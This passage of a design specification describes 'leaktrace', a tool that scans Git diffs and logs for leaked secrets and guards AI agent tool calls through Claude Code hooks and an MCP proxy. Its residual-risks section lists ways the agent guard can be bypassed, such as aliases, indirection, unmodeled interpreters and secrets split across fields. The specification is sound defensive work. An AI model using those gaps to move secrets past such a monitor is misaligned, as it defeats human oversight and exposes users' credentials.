`git_scanner.py` parses Git's zero-context unified diff output into scan units. It must handle multiple files, multiple hunks per file, renames, newly added files, deleted files, binary notices, and `\ No newline at end of file`.

- A file section starts at `diff --git`. The destination path comes from the `+++ ` header: strip the `b/` prefix, strip one trailing tab if present, decode Git C-style quoting if the value is quoted, and ignore a `/dev/null` destination (deleted file, no added lines).
- Hunk headers match `@@ -<old>[,<count>] +<new>[,<count>] @@` optionally followed by a function-context suffix. The new-file start line is `<new>`; with `--unified=0`, added lines in a hunk are consecutive in the new file.
- File headers (`diff --git`, `--- `, `+++ `, mode/index lines, rename lines, binary notices) are recognized only outside a hunk body. A hunk begins at its `@@` header and is consumed until the next `@@` or `diff --git` header (hunk counts, when present, may also bound it), so an added line whose content starts with `++` is never mistaken for a `+++ ` file header.
- Inside a hunk body, every line starting with `+` is added content, even if the rest begins with `++`. Strip exactly one leading `+` and keep the rest. A line starting with `-` does not advance the new-file line counter. A line starting with a space advances the counter and ends the current added run (defensive; `--unified=0` emits no context lines). A `\ No newline at end of file` line is ignored.
- Each contiguous run of added lines becomes one scan unit: `destination_file`, `first_added_line`, and `added_text = "\n".join(lines)`. Hunks with no added lines are skipped. Store cumulative line-start offsets so Section 10.2 can map a multi-line candidate to a line and column. Binary sections produce no units.

### 10.4 Scan modes

**`--staged` (pre-commit)**

- Work tree required. Run `git diff --cached` with the flags in Section 10.1. It must work on an unborn branch with no commits. Parse added-line units and assemble findings with `commit=None`. `commits_scanned=0`. The secret is detected in the index version of the file.

**`--unpushed` (pre-push, D-09)**

- Work tree required. Resolve `HEAD`. If `HEAD` does not exist, return an empty report with a warning `No commits to scan` (exit 0).
- List remote-tracking refs with `git for-each-ref --format=%(refname) refs/remotes`. If at least one exists, select commits with `git rev-list --reverse --topo-order --no-merges HEAD --not <ref...>` (refs are passed only after validation as safe refnames from Git). If none exist, select `git rev-list --reverse --topo-order --no-merges HEAD` and add warning `No remote-tracking branch; scanning all reachable non-merge commits`.
- For each selected commit SHA, find its first parent with `git rev-list --parents -n 1 <sha>`. For a root commit use `git hash-object -t tree /dev/null` as the empty-tree object. Run `git diff` between parent and commit with the Section 10.1 flags, parse added-line hunks, and assemble findings with `commit=<sha>`. A secret added in one unpushed commit stays reported even if a later commit deletes it. Merge commits are skipped in v0.1 (`--no-merges`).
- Secrets already present before the first selected commit are not selected by the diff and are not reported by this mode. Repeated added occurrences across commits are kept as separate findings with different commit SHAs.

**`--ci --range <base>..<head>` (D-08, D-09)**

- Work tree required. Range syntax is exactly two non-empty refs separated by one `..`. Reject `...`, empty sides, extra whitespace, and refs starting with `-`. Resolve both sides to commit SHAs with `git rev-parse --verify <ref>^{commit}`. Invalid refs raise `ScannerError` (exit 2).
- Compute `merge_base` with `git merge-base <base_sha> <head_sha>`. If Git reports no merge base, raise `ScannerError` (exit 2). Count commits with `git rev-list --count <merge_base>..<head_sha>` for `commits_scanned`.
- Scan the net PR diff with `git diff <merge_base> <head_sha>` using the Section 10.1 flags. Destination files and lines are from the `<head>` tree. Assemble findings with `commit=<head_sha>`. This catches conflict resolutions and other changes introduced by merge commits without flagging unchanged base content. A secret added and then removed inside the range is not in the net diff and is not reported by CI mode; unpushed mode reports such transient commits.

**`--log PATH` (D-12)**

- `PATH` must exist. Resolve and stat it. Missing path raises `ScannerError` (exit 2). A top-level symlink passed explicitly is followed to its target; a directory target is walked without following symlinks inside it.
- Single file: it must be a regular file, readable, at most `scanner.max_log_bytes`, and text-like; otherwise raise `ScannerError` (exit 2). This fail-closed rule prevents an explicit oversized, special, binary, or unreadable input from looking clean. Read bytes and check binary: if the first 8,192 bytes contain a NUL byte, raise `ScannerError` naming the display path and `binary file`. Decode UTF-8 with replacement.
- Directory: walk recursively with symlink following disabled, sorting directory names and file names for deterministic order. Skip directories named `.git` and `.leaktrace`. For each non-symlink regular file: unreadable files raise `ScannerError` (fail closed); symlinked files and directories, binary files (NUL in first 8,192 bytes), and files larger than `scanner.max_log_bytes` are skipped and each adds one warning naming the display path and reason. An empty directory adds warning `No log files found` and is clean. Other special files are skipped with a warning.
- `destination_file` is the path relative to `workspace_root` when the file is inside it, otherwise an absolute POSIX path. Scan each physical line as a unit with `destination_line = 1-based line number`; a line's trailing `\r` is not part of the scanned text. `files_scanned` counts files read; `blocks_scanned` counts lines; `commits_scanned=0`. Indexers still run against `workspace_root` before the scan.

### 10.5 Semantic pass in scanners

When a `SemanticGuard` with Ollama requested is passed, each scan unit's text is split into line-aligned blocks of at most 12,000 characters (hard split only when a single line is longer) and each block is analyzed. Semantic findings point to the unit's destination file, the first line of the block (for diff units, mapped through the hunk's line offsets), column 1, with `commit` preserved. Deterministic findings are computed for the whole unit independently. The report carries the last `SemanticStatus`; if any call falls back, add one warning `Ollama unavailable; deterministic scan only: <sanitized error>`. In strict mode the first `SemanticUnavailableError` aborts the scan and reaches the CLI. If Ollama is not requested, make no semantic calls and return `SemanticStatus(requested=False)`.

## 11. CLI and forensic output

### 11.1 Commands and options

`leaktrace` is a Typer application (`leaktrace.cli:app`) with exactly six commands:

```text
leaktrace init
leaktrace install-hooks
leaktrace scan --staged      [--ollama] [--strict]
leaktrace scan --unpushed    [--ollama] [--strict]
leaktrace scan --ci --range BASE..HEAD [--ollama] [--strict]
leaktrace scan --log PATH    [--ollama] [--strict]
leaktrace agent-hook claude pre-tool-use [--block-sensitive-reads] [--monitor]
leaktrace agent-hook claude post-tool-use [--mask-results]
leaktrace mcp-guard [--mask-results] [--block-sensitive-reads] [--monitor] -- COMMAND [ARGS...]
leaktrace audit
```

- `scan` requires **exactly one** of `--staged`, `--unpushed`, `--ci`, or `--log PATH`. None or more than one is a usage error (exit 2). `--range` is required with `--ci` and rejected with every other mode. `--ollama` enables Ollama for this run. `--strict` only matters when Ollama is requested by `--ollama`, config, or environment.
- `agent-hook` accepts only agent `claude` and events `pre-tool-use` and `post-tool-use`; any other values are usage errors (exit 2) before stdin is read. `--mask-results` is accepted only with `post-tool-use`; `--block-sensitive-reads` and `--monitor` are accepted only with `pre-tool-use`; other combinations are usage errors. It reads the hook JSON payload from stdin.
- `mcp-guard` requires a non-empty server command (use `--` to separate proxy options from the server command); otherwise it is a usage error (exit 2). `--mask-results`, `--block-sensitive-reads`, and `--monitor` are opt-in proxy options that must appear before `--` and default to false. Stdout carries only MCP protocol messages.
- `audit` takes no options. It loads configuration and the DB path per Section 5, opens the provenance DB, prints local monitor counts (Section 11.7), and exits 0. It does not run indexers, scans, or Ollama, and it does not modify counts except for normal schema initialization.
- `python -m leaktrace` invokes the same app. Running with no command follows Typer help behavior; unknown commands/options and missing option values are usage errors with exit 2.
- `scan` never prompts. It must be safe in Git hooks and CI, with no TTY and no color support. Rich output must still be readable as plain text. Honor `NO_COLOR` (Rich does this by default).
- Findings go to stdout. Warnings and errors go to stderr. A clean scan prints a short clean summary to stdout. Do not print an empty incident panel.

### 11.2 `leaktrace init`

Operates on the current working directory. It does not require Git.

1. If `.leaktrace.toml` is absent, write `DEFAULT_CONFIG_TEXT` from `config.py` (exactly the Section 5 settings and comments). If it exists, leave it untouched. Never overwrite user configuration.
2. Ensure `.leaktrace/` exists as a directory with mode `0700` on POSIX. If a non-directory occupies that path, raise `ConfigError` (exit 2).
3. Resolve the DB path from the effective configuration and environment per Section 5, then initialize that DB through `ProvenanceMemory` (WAL for the file database, 0600 on POSIX). With a new default config this is `.leaktrace/provenance.db`; an existing config's `memory.db_path` or `LEAKTRACE_DB_PATH` is respected, even outside `.leaktrace/`. Step 2 still creates the local `.leaktrace/` directory.
4. Ensure `.gitignore` exists and contains `.leaktrace/`. If a line equal to `.leaktrace/`, `.leaktrace`, `/.leaktrace/`, or `/.leaktrace` is already present after trimming whitespace, do nothing. Otherwise append `.leaktrace/` on its own line, adding a separating newline first when the existing file is non-empty and lacks a trailing newline. Create `.gitignore` when absent. Never add `.leaktrace.toml` to `.gitignore`.
5. Print a short summary of what exists or was created and exit 0. Running `init` again is idempotent and makes no duplicates. Write failures raise `ConfigError`/`LeakTraceError` and exit 2; some earlier steps may already have completed.

### 11.3 `leaktrace install-hooks`

Installs executable POSIX shell hooks for the current Git work tree. Guarantees:

- Resolve `repo_root` with `git rev-parse --show-toplevel`. Resolve the hooks directory with `git rev-parse --git-path hooks`, resolving a relative result against `repo_root`. This respects worktrees and `core.hooksPath`; by default it is `.git/hooks`. Not being in a Git work tree is a `ScannerError` (exit 2).
- Hook files are named `pre-commit` and `pre-push`. Their exact content is:

```sh
#!/bin/sh
# leaktrace-managed: v0.1
exec leaktrace scan --staged
```

```sh
#!/bin/sh
# leaktrace-managed: v0.1
exec leaktrace scan --unpushed
```

- Preflight both targets before writing either. If either target exists and is not a regular file containing the marker line `# leaktrace-managed: v0.1`, refuse with a clear error and exit 2 without changing either hook. This protects unmanaged user hooks. A target already managed by leaktrace is replaced idempotently.
- Create the hooks directory if absent. Write atomically through a temporary file in the same directory, replace the target, and chmod `0755`. Do not print hook contents containing secrets (the content is static).
- Report both installed paths. If `shutil.which("leaktrace")` returns `None`, print a warning to stderr that the hooks need `leaktrace` on `PATH` (for example after activating the project virtual environment). Installation still succeeds. The hook is fail-closed if the executable is missing.
- Do not run `init` implicitly. Hooks work in initialized and uninitialized repos; an uninitialized repo uses the DB resolution rules in Section 5.

### 11.4 `leaktrace scan` pipeline and exit codes

1. Validate option combinations before touching disk or Git. Load config from cwd (nearest `.leaktrace.toml`) with environment overrides and CLI flags. Resolve `workspace_root`, `repo_root` if available, DB path, and the mode's target (repo root for Git modes; log path otherwise).
2. Open `ProvenanceMemory`. Run `EnvIndexer` when `indexers.env_enabled`, then `ClaudeCodeIndexer` when `indexers.claude_enabled`, using `workspace_root`, `indexers.claude_scope`, and the configured Claude dir. Print each stats error as a warning. Missing Claude directory is silent. An indexer memory failure is an operational error (exit 2); per-file indexer errors are warnings.
3. Build `Detector` and, when Ollama is requested (`--ollama` or config/env enabled), `SemanticGuard(use_ollama=True, strict=strict, sanitizer=detector.redact)`. When not requested, pass a disabled guard or `None`; no network access occurs.
4. Run the selected scanner operation. It returns a `ScanReport` including findings (with `remediation` already filled by `forensics.py` per Section 11.5), counts, warnings, and `semantic` status. For reports where Ollama was requested, replace the report's semantic status with the guard's final status (requested/used/fallback/model/error) and add one fallback warning when applicable.
5. Sort findings as in Section 10.2. Print warnings to stderr first. If findings exist, render the incident panels to stdout and exit **1**. Otherwise print a clean summary and exit **0**.

**Exit codes and precedence**

| Code | Meaning |
|---|---|
| `0` | Scan completed; no findings. Warnings (skipped binary/symlink/oversized directory logs, missing Claude directory, fallback Ollama mode) do not change this. |
| `1` | Scan completed; one or more deterministic, partial, exact, or semantic findings. |
| `2` | Usage error, invalid option combination or range, `ConfigError`, not a Git repository where required, missing/unreadable/oversized explicit log file, Git command failure, memory failure, or strict Ollama failure. No clean claim is made. |

- Strict semantic failure aborts the scan and exits 2 even if deterministic findings were already collected. Print a safe error to stderr; do not print a partial panel, because the scan did not complete.
- `LeakTraceError` subclasses are caught at the CLI boundary, printed to stderr as `<ClassName>: <sanitized message>`, and converted to exit 2. Any unexpected exception is caught at the CLI boundary and printed as `Unexpected internal error (<ClassName>). Details were hidden to protect secrets.` with exit 2. Never enable Rich tracebacks with locals. The CLI never prints Python stack traces.

### 11.5 Forensic output and remediation

Render one Rich `Panel` per finding under a short result header (or an equivalent set of Rich groups that contains the same fields). Every dynamic value is inserted as `rich.text.Text` or through `rich.markup.escape`, so a filename containing `[` cannot inject markup. Each finding panel MUST show:

- **Secret Type**: `label_for_secret_type(secret_type)` plus the raw enum/category code when helpful.
- **Masked Value**: `masked_value` only. For semantic findings, `n/a (semantic)`.
- **Destination**: `destination_file:destination_line`; append `:<destination_column>` when column is meaningful. Include the commit short SHA (first 12 characters) for unpushed/CI findings.
- **Match**: `exact`, `partial`, `unmatched`, or `semantic`. Include confidence from the finding.
- **Origin Trace**: for each origin, source type code and label, `source_location`, optional `session_id`, first seen, last seen, expiry, and any linked file-access evidence (`Read`/`Write` tool, path, source location). When no origin exists, print `No matching origin in Provenance Memory.` Order origins oldest first. Never show raw values.
- **Remediation Commands**: a list generated by the shared remediation helper from the finding, mode, range argument, and log argument. The CLI never executes these commands.

The clean summary states the mode and counts (for example: `leaktrace: no leaks found [mode=staged, blocks=12, files=3, semantic=disabled]`). With fallback, say `semantic=fallback`; with strict failure there is no clean summary. The header for a leaking scan may show mode, finding count, and semantic status; it must not show raw text.

**Remediation helper contract**

The helper lives in `forensics.py` (`remediation_for(finding, mode, *, range_spec=None, log_arg=None)` or equivalent), so guard and scanners can fill `ForensicFinding.remediation` without importing `cli.py`. `mode` is `staged`, `unpushed`, `ci`, `log`, or `guard`. Mode `guard` returns only the first comment (there is no scan command to re-run). The CLI only renders the list.

- First entry for a non-semantic finding: `# Treat this as compromised: rotate or revoke the affected credential now.` For a semantic finding: `# Remove the disclosed content and rotate any credentials it exposes.`
- `staged`: `git restore --staged -- <dest>`, `# Remove the secret from <dest>, then:`, `git add -- <dest>`, `leaktrace scan --staged`.
- `unpushed`: `# Remove the secret from <dest> and rewrite the affected unpushed commits before pushing.`, `leaktrace scan --unpushed`.
- `ci`: `# Remove the secret from <dest> and rewrite the affected branch commits before pushing.`, `leaktrace scan --ci --range <range>`.
- `log`: `# Remove the secret from <dest> and rotate it.`, `leaktrace scan --log <log_arg>`.
- Every interpolated path, range, and log argument is shell-quoted with `shlex.quote`. `<dest>` is the finding's `destination_file`. If the same finding repeats across commits, each panel uses its own destination. Comments are intentionally copy-safe; rotate/rewrite steps are instructions, not automatic actions.

### 11.6 Agent tool guard commands

**`leaktrace agent-hook claude EVENT [OPTIONS]`** (`EVENT` is `pre-tool-use` or `post-tool-use`)

- Invalid agent/event values are usage errors (exit 2) before reading stdin. `--mask-results` is a usage error unless the event is `post-tool-use`; `--block-sensitive-reads` and `--monitor` are usage errors unless the event is `pre-tool-use`. The command reads the hook JSON payload from stdin, up to 10,000,000 characters, and passes it to `tool_guard.handle_claude_hook` (Section 9.6) with the selected options.
- `pre-tool-use`: exit 0 with empty stdout and stderr when allowed. With `--block-sensitive-reads`, read-like tools and recognized shell reads of sensitive local files block with a safe `SENSITIVE_FILE_READ` finding before the tool runs. A blocked call (`LeakBlockedError`) prints only its safe message to stderr and exits 2; Claude Code treats exit 2 as a block and shows stderr to the agent. With `--monitor`, would-be blocks (including read-gate and shell findings when enabled) are recorded in local monitor counts and the hook exits 0 with empty stdout and stderr, so the tool call continues; `--monitor` may be combined with `--block-sensitive-reads`. Malformed input, configuration/memory errors, monitor count-write errors, and unexpected errors also fail closed with a safe stderr message and exit 2 (unexpected exceptions use the hidden-detail message).
- `post-tool-use` without `--mask-results`: exit 0 with empty stdout and stderr after observation. Malformed input or guard failures print a safe message to stderr and exit 1 (Claude Code non-blocking error; the tool already ran); unexpected exceptions use the hidden-detail message and exit 1.
- `post-tool-use --mask-results`: observe provenance and access metadata first. When masking changes the response, print one compact JSON object `{"hookSpecificOutput":{"hookEventName":"PostToolUse","updatedToolOutput":<masked response>}}` to stdout and exit 0. When nothing changes, stdout and stderr are empty and the exit code is 0. If the mask path cannot parse, observe, mask, preserve keys, check the output shape, or encode safely, or when stdin is oversized or cannot be read, print one compact JSON object `{"continue":false,"stopReason":"leaktrace stopped the turn because tool output could not be masked safely."}` to stdout and exit 0, so Claude Code stops the turn without showing raw content. No exception detail or raw value appears on stdout or stderr in this mode.
- In all modes, hook input payloads, tool arguments, and tool responses are never printed or stored raw, and masked output contains only deliberate masked previews. `README.md` documents example Claude Code hook settings; this revision does not write `.claude/settings.json` automatically.

**`leaktrace mcp-guard [OPTIONS] -- COMMAND [ARGS...]`**

- Validates that a server command is present before resolving the guard; a missing command is a usage error (exit 2). Uses `mcp_proxy.run_mcp_proxy(argv, mask_results=mask_results, block_sensitive_reads=block_sensitive_reads, monitor=monitor)` and `ToolGuard(source="mcp")` with the default root cwd. `--mask-results`, `--block-sensitive-reads`, and `--monitor` are opt-in and default to false; all must appear before `--`, so server arguments after `--` are passed through unchanged even if they contain the same text. Config/guard resolution errors, missing executable/start errors, memory errors, and unexpected errors print a safe stderr message and exit 2 via the CLI error boundary (unexpected errors use the hidden-detail message). No stdout is written by leaktrace itself; only MCP protocol messages from the child or synthesized JSON-RPC error responses go to stdout. The child's stderr is inherited.
- With `--block-sensitive-reads`, client `tools/call` requests for read-like tools or recognized shell reads of sensitive local files block with a `-32001` safe error and never reach the server, as specified in Section 9.6.
- With `--monitor`, would-be blocked `tools/call` requests (including read-gate and shell findings when enabled) are recorded in local monitor counts and forwarded to the server unchanged; no `-32001` error is returned. Guard resolution, protocol, and count-write failures still fail closed as in Section 9.6. `--monitor` may be combined with `--mask-results` and `--block-sensitive-reads`.
- With `--mask-results`, server response `result` or `error` payloads are masked before forwarding, and matching tool-call responses are observed first, as specified in Section 9.6. Valid results are not blocked. Clean payloads stay byte-for-byte unchanged. If masking fails, the payload is malformed or over-depth/over-cap, the server sends a batch array, or a response mixes `result` and `error`, the proxy returns a generic `-32603` error and does not forward the raw content. Without the option, results are forwarded unchanged after observation.
- On a clean child exit, the CLI exits with the child's exit code (a signal termination maps to 1). Warnings and errors never include raw tool arguments, results, or exception details.

### 11.7 `leaktrace audit`

- Takes no arguments. Loads config and resolves the DB path per Section 5; opens the DB with `ProvenanceMemory` settings. Config, DB open, or read failures raise a safe error and exit 2 through the CLI error boundary. It never runs indexers, scans, or Ollama.
- With no recorded rows, prints `leaktrace: no monitor counts recorded` to stdout and exits 0. Otherwise prints the header line `leaktrace monitor counts` and one width-safe line per row in the exact form `tool=<tool_name> category=<category> count=<count> hash=<finding_hash>`, ordered by tool name, then category, then finding hash. Output does not wrap, crop, or truncate any field at any terminal width; every row always contains the full sanitized tool name, category, count, and lowercase 64-character finding hash. Never print raw values, masked previews, arguments, paths, session IDs, or source labels. Exit 0 on success.

## 12. Security requirements and residual risks

**Zero-plaintext boundary.** leaktrace guarantees that its own database, WAL/SHM files, logs, errors, and CLI output contain no raw secret. In `--mask-results` mode, the MCP proxy also removes detected raw secrets from server result and error payloads before forwarding them to the agent, and fails closed when a server line cannot be inspected safely; unmasked bytes exist only in the proxy process while observing and masking the result. The Claude Code post-tool-use mask hook prints only masked previews or a static stop decision, never raw tool output. It does not encrypt or clean the original sources: `.env` files, Claude Code transcripts, Git objects, CI artifacts, and logs remain plaintext under their own controls. The provenance DB stores exact SHA-256 hashes, domain-separated n-gram hashes, and deliberate 8-character previews (first 4 and last 4, or `****`). Monitor counts store only a sanitized tool name, finding category, domain-separated finding hash, and count; the finding hash is computed from safe finding fields (including the masked preview) and does not expose the preview or raw value. Secret-bearing file-access paths are sanitized before storage so the secret appears only as its masked preview. It is not encrypted and can be read by the same user and by anyone who obtains the file. SHA-256 hashes of weak or guessable secrets can be brute-forced offline; 0600 file permissions, 0700 state directories, and TTL expiry reduce exposure but do not remove this risk. Do not commit `.leaktrace/`.

**Local metadata.** File-access events store sensitive filenames and session/turn references, not contents. `claude_scope="repo"` limits which transcripts enter local memory; `all` is an explicit broader choice. TTL applies to access events and fingerprints. A missing Claude directory and unsupported or unrelated files are never treated as errors that block work.

**Live agent tool guard.** Tool-call arguments are checked deterministically and against provenance memory before a hook allows the call or the MCP proxy forwards it. For exact local-file tool names, single local-path tokens are exempt from entropy findings only. They are still checked for known signatures and exact or partial provenance matches, so a secret placed in a file name blocks the call. URLs and other values in path-named fields are scanned with entropy enabled. The guard does not inspect or alter ordinary assistant text, direct network calls made by a tool after it starts, or tool arguments sent outside the supported hook/MCP entry points. Tool results and `.env` auto-indexing can put secrets into provenance memory, but only as hashes, masks, and metadata. By default raw values remain in the agent/tool process memory and in whatever context the agent keeps. With `--mask-results`, the MCP proxy observes provenance first when a tool-call response matches, masks detected secrets in response result or error payloads before forwarding, and fails closed on malformed lines, batch arrays, mixed result/error responses, over-depth containers, over-cap JSON-looking strings, and masking or encoding errors. With post-tool-use `--mask-results`, the Claude Code hook observes first and returns a shape-preserving `updatedToolOutput` only when masking changed a value; if masking cannot be done safely, it returns a `continue:false` stop decision instead of exposing the raw result. Masking is off by default and is bounded by detector coverage and provenance n-gram matching; server-initiated requests/notifications, the child's stderr, and the agent's own logs are outside its scope. The Claude hook adapter trusts hook fields for tool name, input, result, cwd, and MCP provenance but never prints them, and fails closed on pre-tool-use errors. Opt-in `--block-sensitive-reads` blocks read-like tools and recognized shell reads of sensitive local files before they run; it is lexical, does not resolve symlinks, and does not cover arbitrary interpreters or unknown readers. The MCP proxy supports stdio JSON-RPC `tools/call` only, rejects malformed/oversize/batch client lines, stores allowed call arguments briefly in process memory until the matching response arrives, and replaces results with a generic error if result observation or opt-in masking fails. An agent that never routes tool calls through the hook or proxy, a server reached over HTTP/SSE instead of stdio, and MCP server stderr or the agent's own logs are outside leaktrace's control. Arbitrary low-entropy secrets from non-`.env` files that the detector does not recognise are not indexed and cannot create partial lineage.

**Monitor mode.** `--monitor` on the Claude pre-tool-use hook and `mcp-guard` keeps the same tool-call, shell side-effect, and enabled sensitive-read checks, but records would-be blocks in `monitor_counts` and lets the call continue. Clean calls add no rows. Counts are local, aggregate, ordered by tool name, category, and finding hash, and have no TTL or automatic reset; delete the local database to reset them. They store no raw values, previews, arguments, file paths, call IDs, session IDs, or source labels. Monitor mode does not log result masking changes and does not make enforcement decisions; each call's count updates are one transaction, and a count-write failure fails closed and blocks the call instead of leaving partial counts or silently losing the audit record. Finding hashes are unkeyed and can be correlated locally or guessed from known finding fields. `leaktrace audit` only reads and renders these counts in a width-safe format.

**Network.** The only network destination is the configured Ollama base URL, validated as loopback before use. Requests ignore proxy environment variables, do not follow redirects, and contain deterministically redacted text. Ollama itself and its logs are outside leaktrace's control; run a trusted local instance. Model output is untrusted input to the JSON parser, is length-limited, and is redacted before display. No telemetry, update checks, or provider validation calls exist.

**Subprocesses.** Git is invoked without a shell. Only validated commit SHAs and refs generated by Git are reused. Range input is validated before use. Environment variables set `LC_ALL=C` and `GIT_TERMINAL_PROMPT=0`; no fetch, push, or remote Git operation runs during scans. Remediation commands are printed only and never executed. Hook installation writes only static scripts and refuses unmanaged hooks.

**Resource bounds.** Enforce the decode depth and attempt budgets, URL-value budget, Base64 blob cap, env file size cap, Claude file size and file count caps, log size cap, JSON nesting cap, and 12,000-character semantic blocks. Directory log scans skip binary, symlinked, and oversized entries with warnings; a skipped artifact could contain a leak, so inspect warnings in CI. Explicit single-file inputs fail closed. Claude hook stdin is capped at 10,000,000 characters; MCP proxy lines are capped at 10,000,000 bytes excluding the trailing newline; tool argument/result extraction uses the Section 9.2 depth cap of 32 and JSON string cap of 2,000,000 characters. Shell side-effect analysis caps each command field at 200,000 characters, nested groups/loops/target commands/`-c`/`eval`/`source` scripts at depth 8, active substitutions at 128 per field, and analyzed loop-body passes at 64 per field; over-limit or malformed commands fail closed without raising or hanging.

**Shell side-effect guard.** The guard analyzes shell command text lexically before execution and blocks sensitive local-file-to-network flows even when no secret value is in the arguments. It never opens or reads the referenced files, resolves symlinks, or executes commands. It models heredocs and here-strings, `xargs`, `find -exec`/`-execdir`/`-ok`/`-okdir`, static and dynamic `eval`/`source` cases, named encoder/archive outputs, basic extra-fd input redirection and duplication, sensitive and tainted globs, `for`/`while`/`until` loops, and leading `if`/`then`/`elif`/`else`/`!` keywords as specified in Section 9.6. Its conservative taint analysis can block some commands that would not actually send secret bytes (for example an unknown filter in a tainted pipeline or quoted glob text). It does not model shell functions, aliases, parameter indirection, full `if`/`case` grammar, environment-variable indirection, command-level brace expansion, arbitrary interpreters or encoders, output-fd duplication to network processes, directory archives named without `.`/a trailing slash, or every command outside the recognized reader/sink patterns; a command outside the recognized patterns can still exfiltrate data. It applies only to shell-like tools and command-named fields in Section 9.6. Parse failures, dynamic `eval`/`source` cases, and resource-limit violations fail closed. Fuzz tests use deterministic seeds to check termination and fail-closed results; they do not prove absence of bypasses.

**Known v0.1 limitations.** Inbound guard traffic is indexed and allowed (D-05). `block_outbound=false` bypasses outbound checks by design. Windowed streaming can release a prefix of a secret longer than the holdback; buffer mode is the safe default. CI mode checks the net diff, so a secret added and removed inside the range is not reported there. Unpushed mode skips merge commits. Raw `.env` values shorter than 4 characters are not indexed, and short secrets below the n-gram run threshold have no partial lineage. The semantic layer is a probabilistic classifier, not a guarantee, and is disabled by default. leaktrace does not rotate credentials; rotation remains a manual step after exposure. The live tool guard blocks secret values in tool-call arguments and recognized shell side-effect flows from sensitive local files to network sinks; it does not redact or rewrite arguments, does not block reading sensitive files by default, performs shell analysis only on command fields of shell-like tools, and depends on detector coverage for secrets returned from non-`.env` files. Opt-in `--block-sensitive-reads` blocks read-like tools and recognized shell readers of sensitive paths before they run. Opt-in Claude Code post-tool-use `--mask-results` masks detected secrets before the model sees the result, requires Claude Code v2.1.121 or later for all-tool `updatedToolOutput`, preserves the tool response shape, and stops the turn on any mask-path failure; it covers successful PostToolUse only, not failed calls, PostToolUseFailure, or transcript history. Shell flow analysis is conservative and lexical; functions, aliases, parameter and environment indirection, full `if`/`case` grammar, arbitrary interpreters or encoders, output-fd duplication, and non-shell tools that read files and make network calls are not fully modeled. Heredocs, `xargs`, `find -exec`, `eval`/`source`, named encoder outputs, basic input fds, globs, loops, and leading control keywords are modeled as specified in Section 9.6, but dynamic or unmodeled constructs can still fail closed or be bypassed. Opt-in MCP result masking is off by default, covers stdio server `result`/`error` payloads, relies on the same detector and provenance coverage (short or unrecognised secrets below the n-gram threshold can pass), fails closed on malformed server lines, batch arrays, mixed payloads, over-depth results, over-cap JSON-looking strings, and masking errors, and does not mask server-initiated notifications/requests. Claude Code hook masking is also opt-in, covers successful PostToolUse responses, and cannot undo already-recorded transcript entries or tool side effects. Tool arguments are scanned per extracted field, so a known secret split into fragments shorter than the n-gram size or spread across separate fields can evade partial matching. It has no semantic layer. Claude Code hooks need manual configuration and `leaktrace` on `PATH`; `mcp-guard` covers stdio MCP servers only, not HTTP/SSE transports or non-`tools/call` traffic, and rejects JSON-RPC batch arrays from clients rather than inspecting them.

## 13. Testing and verification contract

**Environment and isolation**

- Run tests with `uv run pytest` after `uv sync --extra dev`. The system Python 3.9 is not used.
- GitHub Actions CI (`.github/workflows/ci.yml`) runs `uv sync --locked --extra dev` and then `uv run pytest` on Python 3.13 for every push and pull request, with read-only repository permissions.
- Tests use only synthetic secrets shaped to match detector rules, created in fixtures. They must never read the real `~/.claude`, real `.env` files, real environment secrets, or the network. Use `tmp_path`; isolate `HOME`, `XDG_CONFIG_HOME`, and `LEAKTRACE_*` variables for subprocesses.
- Use `httpx.MockTransport` for `OllamaSemanticAnalyzer`/`SemanticGuard` tests. For a CLI `--ollama` success path, use a stub HTTP server bound to `127.0.0.1` on an ephemeral port, or an injected transport. No test may depend on a running Ollama install.
- Real Git tests create repositories under `tmp_path` with fixed `user.name`, `user.email`, and `init.defaultBranch=main`. Hook execution tests prepend the active environment's script directory (`Path(sys.executable).parent`, where the `leaktrace` console script lives) to `PATH` so the static hook finds the executable. Pushes go only to a temporary bare repository under `tmp_path`.
- `pytest-asyncio` runs in auto mode as configured in `pyproject.toml`. All tests must pass with no skipped required cases.

**Required coverage by file**

| File | Must cover |
|---|---|
| `tests/test_config.py` | `DEFAULT_CONFIG_TEXT` parses to default `AppConfig()` and includes every Section 5 key; env overrides and precedence; nearest-config search; DB resolution for explicit relative/absolute paths, config-local, repo-local state, and global fallback; workspace/Claude path resolution; invalid config raises `ConfigError`; non-loopback Ollama URL rejected when requested. |
| `tests/test_detector.py` | Positive case for every signature/type; placeholder and template negatives; entropy strictly above 4.5, minimum length, mixed-letter/digit requirement, UUID and Git-SHA/hex-only filters, overlap suppression; generic assignments; single and recursive Base64 (standard and URL-safe) and hex decoding; depth/attempt budgets; URL query and path secrets; Markdown-image and HTML-image exfiltration; sensitive query parameters; dedupe priority; `redact()`; `raw_value` absent from repr and `model_dump()`. |
| `tests/test_memory_store.py` | File DB uses WAL; record/upsert preserves `created_at` and refreshes expiry; TTL expiry hidden and purged; exact lookup ordering; partial matching at the 9-character boundary, below threshold, non-consecutive n-grams, multiple origins, and `exclude_spans`; `ngram_size` metadata; file-access upsert/TTL/filtering; 0600 files and 0700 state dir on POSIX. Zero-plaintext test writes a long synthetic secret, checkpoints and reads `provenance.db`, `-wal`, and `-shm` bytes, and asserts the full raw value and an unmasked middle slice (length at least the n-gram size, excluding the preview) are absent. Assert reprs and errors are clean. Monitor counts increment, validate safe keys and hashes, ignore expiry, stay sorted, and batch writes roll back atomically on failure. |
| `tests/test_semantic.py` | Mocked request has `stream=false`, `format=json`, model, temperature 0, and no raw deterministic secret (redaction happens before send); category aliases and unknown categories; confidence clamping; explanation sanitizing and length cap; code-fence parsing; malformed JSON/missing response/HTTP error/timeout fallback; strict mode raises `SemanticUnavailableError`; fallback caching; non-loopback URL rejected before transport use; error strings contain no raw input. |
| `tests/test_indexers.py` | Env: `.env`, `.env.local`, nested files, export/quotes/comments, line numbers, template skip, skipped directories, symlink skip, size-limit error, sensitive-key short values, idempotent re-index. Claude: missing directory empty; JSONL and JSON formats; malformed line; session/turn locations; sanitized session ID; repo scope includes matching cwd and excludes other repo and unknown-hint files; `all` includes everything; settings/credential files and symlinks skipped; access events for sensitive Read/Write paths only; non-sensitive paths ignored; access event TTL. |
| `tests/test_forensics.py` | Finding assembly from seeded memory: exact, partial, and unmatched matches; entropy-disabled assembly keeps signatures and provenance; ordering; offset-to-line mapping; semantic-to-finding conversion; remediation strings for every mode including `guard`; file-access lineage attaches to matching `ENV_FILE` and same-session `CLAUDE_CODE` origins, and does not attach on session, path, or expiry mismatch. Monitor finding hash is deterministic, domain-separated, and changes with category, masked value, detector, or match kind. |
